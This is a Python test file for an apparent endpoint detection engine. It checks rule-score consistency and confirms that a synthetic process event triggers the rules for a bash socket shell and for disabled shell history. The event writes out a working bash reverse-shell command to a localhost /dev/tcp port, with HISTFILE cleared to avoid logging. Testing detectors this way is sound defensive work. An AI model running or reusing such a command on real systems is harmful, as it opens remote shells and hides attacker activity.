from datetime import UTC, datetime
from uuid import uuid4

from aegisx_api.detection.behavior_risk import BEHAVIOR_DIMENSIONS, BEHAVIOR_SCORES
from aegisx_api.detection.defaults import create_default_engine
from aegisx_api.detection.rules.command_line import (
    BEHAVIOR_DIMENSIONS as RULE_DIMENSIONS,
)
from aegisx_api.detection.rules.command_line import command_line_rules
from aegisx_api.models.event import Event


def test_behavior_rule_and_policy_metadata_cannot_drift() -> None:
    rules = command_line_rules()
    assert {rule.rule_id: rule.score_contribution for rule in rules} == BEHAVIOR_SCORES
    assert RULE_DIMENSIONS == BEHAVIOR_DIMENSIONS
    assert len(rules) == 21


def test_default_engine_evaluates_realistic_shell_command_evidence() -> None:
    now = datetime.now(UTC)
    event = Event(
        id=uuid4(),
        device_id=uuid4(),
        schema_version=1,
        timestamp=now,
        event_type="process.command_line_observed",
        source="process_snapshot",
        severity_hint="normal",
        metadata_={},
        process_id=42,
        executable="/bin/bash",
        data={
            "pid": 42,
            "ppid": 1,
            "name": "bash",
            "user": "student",
            "executable": "/bin/bash",
            "started_at": now.isoformat(),
            "command_line_complete": True,
            "command_line": [
                "/bin/bash",
                "--noprofile",
                "--norc",
                "-c",
                "HISTFILE=/dev/null; /bin/bash --noprofile --norc -i "
                "> /dev/tcp/127.0.0.1/12345 0<&1 2>&1; wait",
            ],
        },
    )
    matched = {
        result.rule_id: result.score_contribution
        for result in create_default_engine().evaluate(event)
    }
    assert matched == {"BASH_SOCKET_SHELL_V1": 90, "SHELL_HISTORY_DISABLE_V1": 35}
